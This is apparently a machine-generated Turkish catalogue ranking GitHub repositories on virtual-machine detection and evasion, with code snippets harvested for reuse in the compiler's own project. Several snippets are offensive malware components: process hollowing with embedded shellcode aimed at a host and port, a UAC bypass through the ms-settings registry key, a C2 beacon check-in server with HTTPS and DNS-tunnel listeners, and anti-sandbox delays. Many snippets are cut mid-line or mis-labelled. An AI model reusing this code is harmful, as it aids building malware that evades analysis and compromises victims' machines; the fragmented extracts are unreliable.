# ALGORİTMA KATALOĞU (FIRSTSCAN_LAB) — 23.7K repo, 577.7M satır canlı analizden üretildi

> HARDCORE_EAT (gh_hardcore.py, MOD-14) çıktısı · kaynak: firstscan.md KALAN havuzu (60.737 benzersiz evren − 36.308 öncece işlenen) · tema: VM tespit/engelleme/bypass (CPUID, WMI/SMBIOS, MAC, artefakt, anti-debug, hook)


## 1. Yöntem dağılımı (hangi teknik kaç repoda görüldü)

| teknik | vuruş | repo | repo % |
|---|---|---|---|
| vm_strings | 700.1K | 5.4K | 22.7% |
| binary_ops | 87.3K | 3.0K | 12.8% |
| hook_bypass | 38.3K | 2.5K | 10.5% |
| disk_bios | 108.5K | 1.9K | 8.1% |
| smbios_wmi | 37.5K | 1.8K | 7.6% |
| hwid_fp | 27.7K | 1.4K | 6.0% |
| cpuid_vendor | 65.3K | 1.3K | 5.4% |
| proc_window | 18.4K | 1.2K | 4.9% |
| sidt_sgdt | 14.4K | 1.1K | 4.7% |
| vmx_patch | 20.8K | 1.0K | 4.2% |
| file_artifact | 22.9K | 951 | 4.0% |
| registry_probe | 33.8K | 859 | 3.6% |
| timing_att | 6.6K | 832 | 3.5% |
| mac_oui | 8.1K | 746 | 3.1% |
| brand_strings | 14.2K | 683 | 2.9% |
| anti_debug | 11.8K | 581 | 2.4% |
| rdtsc_probe | 6.7K | 502 | 2.1% |
| vmcall_port | 32.7K | 405 | 1.7% |
| gui_tool | 392.3K | 392 | 1.7% |
| io_backdoor | 2.9K | 302 | 1.3% |
| hyperv_leaf | 771 | 115 | 0.5% |

## 2. Bağımlılık sıralaması (kütüphane ekosistemi)

`numpy`, `@types/node`, `typescript`, `react`, `requests`, `react-dom`, `pandas`, `matplotlib`, `@types/react`, `eslint`, `@types/react-dom`, `cv2`, `flask`, `express`, `@vitejs`, `@vitejs/plugin-react`, `vite`, `dotenv`, `pil`, `axios`, `sklearn`, `tailwindcss`, `autoprefixer`, `torch`, `lucide-react`


## 3. En yüksek puanlı 25 repo (kendi projemize katacak kaynaklar)

| # | repo | puan | satır | teknikler |
|---|---|---|---|---|
| 1 | hamter-spx/attireformatic | 936.0 | 171.8K | hook_bypass,vm_strings,smbios_wmi,anti_debug,registry_probe |
| 2 | konstantinosa/vmaware | 874.5 | 26.2K | vm_strings,sidt_sgdt,cpuid_vendor,smbios_wmi,registry_probe |
| 3 | roadmvn/c-full-offensive-course | 751.5 | 105.8K | proc_window,anti_debug,vm_strings,hook_bypass,registry_probe |
| 4 | rf-peixoto/studies | 736.5 | 33.6K | vm_strings,io_backdoor,cpuid_vendor,file_artifact,disk_bios |
| 5 | steven42121/flightgear_ctf | 705.0 | 26.2K | vm_strings,cpuid_vendor,smbios_wmi,sidt_sgdt,anti_debug |
| 6 | congnguyen1420/file_infect_virus_tech | 703.5 | 13.7K | vm_strings,smbios_wmi,anti_debug,file_artifact,cpuid_vendor |
| 7 | proctoring/al-khaser | 701.0 | 12.1K | vm_strings,smbios_wmi,anti_debug,file_artifact,cpuid_vendor |
| 8 | retr0-13/al-khaser | 698.5 | 11.9K | vm_strings,smbios_wmi,anti_debug,file_artifact,cpuid_vendor |
| 9 | aeondave/omamori | 690.5 | 11.9K | vm_strings,cpuid_vendor,anti_debug,smbios_wmi,rdtsc_probe |
| 10 | h0tcha/alkhaser | 690.5 | 11.8K | vm_strings,smbios_wmi,anti_debug,file_artifact,cpuid_vendor |
| 11 | vienna-0ffh/agenticvtdebug | 680.5 | 151.4K | vmcall_port,hook_bypass,binary_ops,anti_debug,vmx_patch |
| 12 | wanhu-nie/wkdefender | 656.5 | 54.4K | binary_ops,rdtsc_probe,anti_debug,timing_att,cpuid_vendor |
| 13 | karust/cuckoo-docker | 646.0 | 85.3K | vm_strings,registry_probe,smbios_wmi,hook_bypass,proc_window |
| 14 | itsmehrawrxd/rawrz-http-encryptor | 641.0 | 74.3K | smbios_wmi,hook_bypass,vm_strings,hwid_fp,registry_probe |
| 15 | itsmehrawrxd/itsmehrawrxd | 630.0 | 95.3K | hook_bypass,vm_strings,anti_debug,hwid_fp,registry_probe |
| 16 | fra-sm/captainhook | 627.0 | 5.9K | proc_window,anti_debug,vm_strings,timing_att,registry_probe |
| 17 | kirin2461/dynam | 608.0 | 129.7K | hook_bypass,hwid_fp,vm_strings,mac_oui,file_artifact |
| 18 | swe-train/kevoreilly__capev2 | 606.5 | 117.8K | vm_strings,binary_ops,registry_probe,brand_strings,proc_window |
| 19 | martins3/martins3.github.io | 600.5 | 103.5K | vm_strings,disk_bios,brand_strings,file_artifact,timing_att |
| 20 | cheatoid/nanos-world-vault | 599.0 | 483.0K | vm_strings,anti_debug,timing_att,proc_window,hook_bypass |
| 21 | kernelwernel/vmaware | 596.0 | 20.0K | vm_strings,cpuid_vendor,sidt_sgdt,smbios_wmi,hook_bypass |
| 22 | seclab-ucr/koobe | 591.0 | 947.3K | vm_strings,disk_bios,smbios_wmi,file_artifact,cpuid_vendor |
| 23 | bluhm/sys | 584.5 | 1.9M | vmcall_port,vmx_patch,cpuid_vendor,vm_strings,smbios_wmi |
| 24 | ctxis/capemon | 578.5 | 57.9K | anti_debug,vm_strings,registry_probe,hook_bypass,proc_window |
| 25 | qir4ni/rust-for-malware-development | 578.0 | 47.0K | vm_strings,proc_window,file_artifact,registry_probe,cpuid_vendor |

## 4. Hasat edilmiş algoritma parçaları (en iyi gerçek kodlar)


### CPUID_IO

**`onCpuid`** — fra-sm/captainhook (puan 627.0):

```js
function onCpuid (context) {
        if (Process.pointerSize === 4)
        {
            if (context.eax.toInt32() === 1)
            {
                //set 31st bit of ecx to 0
                let mask = ~(1 << 31);
                context.ecx = ptr(mask & context.ecx.toInt32());
                send("[CPU Fingerprinting] CPUID(EAX=0x1)");
            }
                
            if (context.eax.toInt32() === 1073741824)
            {
                //set the returned content to 0
                context.ebx = ptr(0);
                context.ecx = ptr(0);
                context.edx = ptr(0);
                send("[CPU Fingerprinting] CPUID(EAX=0x40000000)");
            }
        }
  
```

**`patch_kernel_cpuid_c`** — b33do/poof (puan 504.0):

```py
def patch_kernel_cpuid_c(base_dir):
    """Strip hypervisor presence from CPUID leaves 0x1, 0x40000000-0x400000FF and mask Leaf 7 EDX."""
    path = os.path.join(base_dir, 'arch/x86/kvm/cpuid.c')
    if not os.path.exists(path):
        print(f"[-] {path} not found")
        return
    with open(path, 'r') as f:
        content = f.read()

    # Part 1: Mask CPUID hypervisor bit and hypervisor leaves
    cpuid_patch = """\tu32 orig_eax = eax;
\tkvm_cpuid(vcpu, &eax, &ebx, &ecx, &edx, false);
\t/* --- Hardened KVM: Strip hypervisor presence --- */
\tif (orig_eax == 1) {
\t\tecx &= ~(1 << 31); /* Clear Hypervisor Present bit */
\t}
\tif (orig_eax >= 0x40000000 && orig_eax <= 0x400000FF) {
\t\t
```

**`patch_kernel_vmx_h`** — b33do/poof (puan 504.0):

```py
def patch_kernel_vmx_h(base_dir):
    """Add TSC tracking fields to struct vcpu_vmx."""
    path = os.path.join(base_dir, 'arch/x86/kvm/vmx/vmx.h')
    # Register fields in include/linux/kvm_host.h instead of vmx.h
    pass


def patch_kernel_vmx_c(base_dir):
    """Inject handle_cpuid dynamic scaling exit handler and disable RDTSC/RDTSCP intercepts in vmx.c."""
    path = os.path.join(base_dir, 'arch/x86/kvm/vmx/vmx.c')
    if not os.path.exists(path):
        print(f"[-] {path} not found — skipping VMX code patch")
        return
    with open(path, 'r') as f:
        content = f.read()

    # Part 1: Inject dynamic hardware-level TSC scaling handle_cpuid function
    handlers_code = """/*
```

**`backdooring`** — darknode-official/darknode-web (puan 497.5):

```js
function backdooring and persistence',
      'Session tracking and credential management',
      'Logging of all actions for reporting'
    ]
  },
  {
    name: 'CloudMapper',
    cloud: 'aws',
    category: 'Inventory',
    description: 'Generates network topology diagrams of AWS environments and identifies public exposure of resources. Helps visualize VPC architecture, security groups, and network connectivity.',
    repository: 'https://github.com/duo-labs/cloudmapper',
    install: 'git clone https://github.com/duo-labs/cloudmapper.git\ncd cloudmapper\npip install -r requirements.txt\npython setup.py install',
    usage: 'python cloudmapper.py collect --account <account-name>\npython clo
```


### WMI_SMBIOS

**`checkEmulationRegistry`** — fra-sm/captainhook (puan 627.0):

```js
function checkEmulationRegistry(reg, func, isUtf16)
    {
        if (!isUtf16)
        {
            let to_check1 = reg.readAnsiString().toLowerCase();
            if (to_check1.includes("vpcbus") ||
                to_check1.includes("vpcuhub") ||
                to_check1.includes("vpc-s3") ||
                to_check1.includes("msvmmouf") ||
                to_check1.includes("ven_5333"))
            {
                send(`[Emulation] VirtualPC - registry key checked via ${func}: ${reg.readAnsiString()}`);
                reg.writeAnsiString('meow');
            }
            if (to_check1.includes("xen"))
            {
                send(`[Emulation] Xen - registry key checked via $
```

**`wmiExec`** — fra-sm/captainhook (puan 627.0):

```js
function wmiExec (context) {
        Memory.protect(context.r10, Process.pageSize, 'rwx');
        //this prints test.exe!CWbemObject::GetUnmarshalClass
        console.log(DebugSymbol.fromAddress(context.r10)); //this should be the location of ExecQuery inside the test.exe binary, but it's not
        //console.log(hexdump(context.r10));
    } */

	for (let thread of threads)
    {
        //threadIds.push(thread.id);
        //console.log(thread.id);

        //consider writing a "CModule" instead to improve performance
        Stalker.follow(thread.id, {
            events: {
                exec: false, //trace every instruction
                block: false,
                compile: true
```

**`checkFirmwarePresent`** — larshson/vboxwebber (puan 375.0):

```py
   def checkFirmwarePresent(self, _arg_firmwareType, _arg_version):
       """
        Check if this VirtualBox installation has a firmware
        of the given type available, either system-wide or per-user.
        Optionally, this may return a hint where this firmware can be
        downloaded from.
      
        :param _arg_firmwareType: Type of firmware to check.
        :param _arg_version: Expected version number, usually empty string (presently ignored).


        :return: If firmware of this type and version is available.
        :rtype: boolean

       """
   
       req = (self.handle,)
       req += (_arg_firmwareType,)
       req += (_arg_version,)
       val = self.mgr.getServ
```

**`download_seabios`** — secsamdev/cancamusa (puan 329.0):

```py
def download_seabios():
    SEABIOS_PATH = tempfile.mkdtemp()
    process = subprocess.Popen(['git','clone','https://github.com/coreboot/seabios.git'], stdout=subprocess.PIPE, cwd=SEABIOS_PATH)
    output, error = process.communicate()
    p_status = process.wait()
    process.terminate()
    SEABIOS_PATH = os.path.join(SEABIOS_PATH,'seabios')
    return SEABIOS_PATH

def compile_cloned_bios(bios,output_bios, SEABIOS_PATH=None):
    """[summary]
    Use information extracted from a Windows machine to compile a seabios that shows the same
    information as te original one.
    Information extracted using: Get-WmiObject Win32_Bios | ConvertTo-Json
    Args:
        bios (string): [description
```


### TIMING_IDT

**`getScanHistory`** — lucky-om/threatatlas (puan 211.5):

```js
function getScanHistory(): HistoryItem[] {
  try {
    const raw = localStorage.getItem(HISTORY_STORAGE_KEY);
    if (!raw) return [];
    const parsed = JSON.parse(raw);
    return Array.isArray(parsed) ? parsed : [];
  } catch (_) {
    return [];
  }
}

export function addScanHistoryItem(item: Omit<HistoryItem, 'timestamp'>): void {
  try {
    const history = getScanHistory();
    // Remove if already exists with same target to push to top
    const filtered = history.filter(h => h.target.toLowerCase() !== item.target.toLowerCase() && h.id !== item.id);
    
    const newItem: HistoryItem = {
      ...item,
      timestamp: Date.now()
    };

    const updated = [newItem, ...filtered].sl
```

**`getScanInfo`** — yangbh/hammer (puan 191.5):

```py
def getScanInfo():
	# globalVar.scan_task_dict_lock.acquire()
	# pprint(globalVar.scan_task_dict)
	scanid = globalVar.scan_task_dict['scanID']
	server = globalVar.scan_task_dict['server']
	token = globalVar.scan_task_dict['token']
	# globalVar.scan_task_dict_lock.release()
	return {'scanid':scanid,'server':server,'token':token}

def getSubProInfo():
	# print 'getting sub process info'
	# globalVar.scan_task_dict_lock.acquire()
	services = globalVar.scan_task_dict['subtargets']
	# print 'services:'
	# print(services)
	# globalVar.scan_task_dict_lock.release()
	target = None
	if services.has_key('target'):
		if services['target'].has_key('ip'):
			target = services['target']['ip']
		elif servi
```

**`simulate_cryp03_mac_timing`** — auking45/humanoid-sec-platform (puan 165.5):

```py
    def simulate_cryp03_mac_timing(expected_mac: bytes, test_mac: bytes, constant_time: bool) -> Tuple[bool, str, Dict[str, Any]]:
        """
        CRYP-03: Variable-Time (Early Exit) vs Constant-Time MAC Comparison.
        - If constant_time=False: Loop exits on first non-matching byte, leaking index of mismatch via execution time.
        - If constant_time=True: Uses hmac.compare_digest / CRYPTO_memcmp, checking all bytes regardless of mismatches.
        """
        if not constant_time:
            # Variable-time comparison (vulnerable memcmp)
            matched_bytes = 0
            for b1, b2 in zip(expected_mac, test_mac):
                if b1 != b2:
                    break

```

**`setScanStep`** — nailooog/machinoscope-95 (puan 150.5):

```js
function setScanStep(done, total, text) {
    var pct = total > 0 ? (done / total) * 100 : 0;
    setProgress(pct);
    if (dom.scanPanelCount) dom.scanPanelCount.textContent = done + ' / ' + total;
    if (text) setSplashStatus(text);
    state.scanProgressText = done + ' / ' + total;
    if (dom.statusProgress) {
      dom.statusProgress.textContent = state.scanning ? done + ' / ' + total : total + ' 模块';
    }
    if (dom.toolbarStage) dom.toolbarStage.textContent = text || state.currentStage;
    updateStatusBar();
  }

  function setScanningUI(scanning) {
    state.scanning = scanning;
    if (dom.toolbar) dom.toolbar.classList.toggle('scanning', scanning);
    $$('[data-action="rescan"
```


### ARTIFACT_MAC

**`open_process`** — hamter-spx/attireformatic (puan 936.0):

```py
    def open_process(cls,pid):
        return cls.k32.OpenProcess(cls.PROCESS_ALL_ACCESS,False,pid)
    @classmethod
    def get_pid_by_name(cls,name):
        import ctypes
        k32=ctypes.windll.kernel32
        snapshot=k32.CreateToolhelp32Snapshot(0x00000002,0)
        pe=w.PROCESSENTRY32W()
        pe.dwSize=ctypes.sizeof(pe)
        if k32.Process32FirstW(snapshot,byref(pe)):
            while True:
                if name.lower() in pe.szExeFile.lower():
                    k32.CloseHandle(snapshot)
                    return pe.th32ProcessID
                if not k32.Process32NextW(snapshot,byref(pe)): break
        k32.CloseHandle(snapshot)
        return 0

# ==================
```

**`process_hollowing`** — hamter-spx/attireformatic (puan 936.0):

```py
def process_hollowing(target_exe="notepad.exe",shellcode=None,host=None,port=4444):
    CryptoEngine.anti_sandbox_sleep()
    # Generate shellcode
    if not shellcode:
        import socket as _s;ip=_s.inet_aton(host or "127.0.0.1");pb=struct.pack('>H',port)
        sc=(b"\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50\x52\x51\x56\x48\x31\xd2\x65"+
            b"\x48\x8b\x52\x60\x48\x8b\x52\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7"+b"\x4a\x4a\x4d\x31\xc9"+
            b"\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41\xc1\xc9\x0d\x41\x01\xc1\xe2\xed"+
            b"\x52\x41\x51\x48\x8b\x52\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00"+
            b"\x48\x85\xc0\x74\x67\x
```

**`process_entry`** — rf-peixoto/studies (puan 736.5):

```py
def process_entry(
    entry: FTPEntry,
    args,
    log: logging.Logger,
) -> tuple[FTPEntry, bool, Optional[int], Optional[DownloadStats]]:
    """
    Returns (entry, is_valid, size_bytes_or_None, dl_stats_or_None).
    """
    # ── Credential check ──
    valid = ftp_test(entry, args.timeout, args.retries)
    if not valid:
        return entry, False, None, None

    # ── Size calculation ──
    size_bytes = None
    if args.size:
        size_bytes = ftp_du(entry, args.timeout)

    # ── Download ──
    dl_stats = None
    if args.download:
        safe_host = re.sub(r'[:/\\]', '_', f"{entry.host}_{entry.port}" if entry.port != 21 else entry.host)
        target_dir = Path(args.output
```

**`process`** — rf-peixoto/studies (puan 736.5):

```py
def process(entries: list[dict]):
    """Do whatever you want with the new batch of domains here."""
    if not entries:
        print("  (no new domains)")
        return

    counts = Counter(e["domain"] for e in entries)
    print(f"  {len(entries)} events | {len(counts)} unique domains")

    # Top 10 most seen this cycle
    for domain, n in counts.most_common(10):
        print(f"    {n:>4}x  {domain}")


def main():
    print("Domain Collector started — polling every 5 minutes.")
    print(f"Feed: {FEED_URL}\n")

    since = None

    # On first run, get the current timestamp so we only collect future data.
    since = datetime.now(timezone.utc).isoformat()

    while True:
        no
```


### BYPASS_HOOK

**`uac_bypass`** — hamter-spx/attireformatic (puan 936.0):

```py
def uac_bypass(command=None):
    CryptoEngine.anti_sandbox_sleep()
    cmd=command or f"cmd.exe /c start {sys.executable}"
    key_path="Software\\Classes\\ms-settings\\Shell\\Open\\command"
    # Backup original
    try:
        hKey=w.HKEY()
        if WinAPI.a32.RegOpenKeyExW(WinAPI.HKEY_CURRENT_USER,key_path,0,WinAPI.KEY_WRITE|WinAPI.KEY_READ,byref(hKey))==0:
            buf=create_string_buffer(1024)
            sz=w.DWORD(1024)
            if WinAPI.a32.RegQueryValueExW(hKey,"DelegateExecute",None,None,buf,byref(sz))==0:
                original=buf.value
                WinAPI.a32.RegDeleteValueW(hKey,"DelegateExecute")
            # Set new command
            WinAPI.a32.RegSetValue
```

**`reminder_dispatcher`** — rf-peixoto/studies (puan 736.5):

```py
async def reminder_dispatcher(context: ContextTypes.DEFAULT_TYPE) -> None:
    now_local = datetime.now(TZ)
    rows = get_due_reminders(now_local)

    for row in rows:
        reminder_id = row["id"]
        chat_id = row["chat_id"]
        reminder_text = row["reminder_text"]
        remind_at = datetime.fromisoformat(row["remind_at_iso"]).astimezone(TZ)

        try:
            await context.bot.send_message(
                chat_id=chat_id,
                text=(
                    f"⏰ <b>Reminder</b>\n"
                    f"When: <b>{format_dt(remind_at)}</b>\n"
                    f"Text: {reminder_text}"
                ),
                parse_mode=ParseMode.HTML,
            )
 
```

**`patch_plugins`** — seclab-ucr/koobe (puan 591.0):

```py
    def patch_plugins(self, content):
        try:
            index = content.index("pluginsConfig.%s" %
                                  "ModuleExecutionDetector")
            index = content.index('{', index)
            content = content[:index + 1] + '''\n    mod_1 = {
        moduleName = "vmlinux",
        kernelMode = true,
    },\n''' + content[index + 1:]
        except ValueError as e:
            pass
        return content

    def patch_launch(self, args):
       content = self.loadconfig("launch-s2e.sh")
       replacement = "export S2E_CONFIG=${ENV_DIR}/projects/%s/s2e-config.lua" % args.project
       content = content.replace("export S2E_CONFIG=s2e-config.lua",
           
```

**`patch_launch`** — seclab-ucr/koobe (puan 591.0):

```py
    def patch_launch(self, args):
       content = self.loadconfig("launch-s2e.sh")
       replacement = "export S2E_CONFIG=${ENV_DIR}/projects/%s/s2e-config.lua" % args.project
       content = content.replace("export S2E_CONFIG=s2e-config.lua",
                                 replacement, 1)
       content = content.replace("QEMU_MEMORY=", "QEMU_MEMORY=1024M #", 2)
       if args.syzkaller:
           content = content.replace(
               "-serial file:serial.txt",
               "-serial stdio -net user,host=10.0.2.10", 2)
       self.saveconfig(content, "launch-s2e.sh")

    def patch_bootstrap(self, args):
        if not args.force and os.path.exists(
                self.project_f
```


### ANTI_DEBUG

**`kusershdDebuggerEnabled`** — fra-sm/captainhook (puan 627.0):

```js
function kusershdDebuggerEnabled()
    {
        MemoryAccessMonitor.enable({base: KUSER_SHARED_DATA, size: Process.pageSize}, {
            onAccess: function (details) {
                console.log(details.operation, details.from, details.address);
                if (details.address.equals(KUSER_SHARED_DATA.add(KdDebuggerEnabledOffset)) &&
                    appModules.has(details.from))
                {
                    send("[Memory Fingerprinting] KUSER_SHARED_DATA->KdDebuggerEnabled");
                    //patch the calling code somehow
                }
                else if (details.address.equals(KUSER_SHARED_DATA.add(InterruptTimeOffset)) &&
                         appMod
```

**`get_pe_debug_data`** — epeius/ffuzz (puan 401.0):

```py
def get_pe_debug_data(filename):
    try:
        pe = PE(filename)
    except IOError, e:
        print e
        sys.exit(-1)
    dbgstruct = pe.DIRECTORY_ENTRY_DEBUG[0].struct
    addr = dbgstruct.PointerToRawData
    sz = dbgstruct.SizeOfData
    f = open(filename)
    f.seek(addr)
    dbgdata = f.read(sz)
    f.close()
    return dbgdata, DebugDirectoryType._decode(dbgstruct.Type,{})

def get_dbg_fname(dbgdata):
    from pdbparse.dbgold import IMAGE_DEBUG_MISC
    dbgstruct = IMAGE_DEBUG_MISC.parse(dbgdata)

    return dbgstruct.Strings[0].split('\\')[-1]

def get_rsds(dbgdata):
    dbg = CV_RSDS_HEADER.parse(dbgdata)
    guidstr = "%08x%04x%04x%s%x" % (dbg.GUID.Data1, dbg.GUID.Data2,
 
```

**`parse_debug_directory`** — epeius/ffuzz (puan 401.0):

```py
    def parse_debug_directory(self, rva, size):
        """"""

        dbg_size = Structure(self.__IMAGE_DEBUG_DIRECTORY_format__).sizeof()

        debug = []
        for idx in xrange(size/dbg_size):
            try:
                data = self.get_data(rva+dbg_size*idx, dbg_size)
            except PEFormatError, e:
                self.__warnings.append(
                    'Invalid debug information. Can\'t read ' +
                    'data at RVA: 0x%x' % rva)
                return None

            dbg = self.__unpack_data__(
                self.__IMAGE_DEBUG_DIRECTORY_format__,
                data, file_offset = self.get_offset_from_rva(rva+dbg_size*idx))

            if not dbg
```

**`_debugfs_dir_read`** — kwjjyn/px (puan 366.0):

```py
    def _debugfs_dir_read(self, path):
        dfs = {}

        log("DebugFS state for %s" % (path), "")
        log_level_inc(add=2)

        _, out = cmd('ls ' + path)
        for f in out.split():
            p = os.path.join(path, f)
            if os.path.isfile(p):
                _, out = cmd('cat %s/%s' % (path, f))
                dfs[f] = out.strip()
            elif os.path.isdir(p):
                dfs[f] = DebugfsDir(p)
            else:
                raise Exception("%s is neither file nor directory" % (p))

        log_level_dec()
        log("DebugFS state", dfs)
        log_level_dec()

        return dfs

class NetdevSim:
    """
    Class for netdevsim netdevice and its
```


### DIGER

**`beacon_checkin`** — hamter-spx/attireformatic (puan 936.0):

```py
def beacon_checkin():
    """Beacon check-in endpoint"""
    data = request.get_data(as_text=True)
    try:
        raw = base64.b64decode(data)
        iv = raw[:12]
        # Try to identify implant by trying known active beacons
        db = sqlite3.connect(DB)
        beacons = db.execute("SELECT id FROM beacons WHERE status='alive'").fetchall()
        db.close()

        beacon_data = None
        implant_id = None
        for (bid,) in beacons:
            key = derive_key(bid)
            try:
                cipher = AES.new(key, AES.MODE_GCM, nonce=iv)
                tag = raw[12:28]; ct = raw[28:]
                plain = cipher.decrypt_and_verify(ct, tag)
                beacon_d
```

**`check_auth`** — hamter-spx/attireformatic (puan 936.0):

```py
def check_auth():
    if request.path.startswith('/panel') and not session.get('auth'):
        if request.path == '/panel/login': return
        return redirect('/')
    # API routes no auth needed (beacons authenticate via AES-GCM)

# ===== LISTENER THREADS =====
def start_https_listener(port=443):
    app.run(host='0.0.0.0', port=port, ssl_context='adhoc', threaded=True)

def start_dns_listener():
    """DNS TXT tunnel listener"""
    import socket
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind(('0.0.0.0', 53))
    print("[DNS] Listener on port 53")
    known_beacons = set()
    while True:
        data, addr = sock.recvfrom(512)
        # Parse DNS query, extra
```

**`anti_sandbox_sleep`** — hamter-spx/attireformatic (puan 936.0):

```py
    def anti_sandbox_sleep():
        t=random.uniform(0.5,3.0)
        time.sleep(t)

# ================================================================
# WIN32 API HELPERS
# ================================================================
class WinAPI:
    k32=windll.kernel32
    u32=windll.user32
    a32=windll.advapi32
    ntdll=windll.ntdll

    MEM_COMMIT=0x1000;MEM_RESERVE=0x2000;MEM_RELEASE=0x8000
    PAGE_EXECUTE_READWRITE=0x40;PAGE_READWRITE=0x04
    PROCESS_ALL_ACCESS=0x1F0FFF;PROCESS_CREATE_THREAD=0x0002
    PROCESS_VM_OPERATION=0x0008;PROCESS_VM_WRITE=0x0020
    PROCESS_QUERY_INFORMATION=0x0400;PROCESS_VM_READ=0x0010
    PROCESS_DUP_HANDLE=0x0040;THREAD_ALL_ACCESS=0x1F03FF
    C
```

**`arg_check`** — konstantinosa/vmaware (puan 874.5):

```py
def arg_check():
    # get the raw technique table which includes a lot of junk
    def fetch():
        # fetch file content
        with open("../src/vmaware.hpp", 'r') as vmaware:
            header_content = vmaware.readlines()

        # reversed since the table is at the very end of the vmaware.hpp file 
        header_content.reverse()

        # breakpoint
        keyword = "// START OF TECHNIQUE TABLE"

        # fetch index of breakpoint
        index_of_keyword = next((i for i, line in enumerate(header_content) if keyword in line), None)

        # remove everything before the breakpoint for simplification
        if index_of_keyword is not None:
            header_content = heade
```
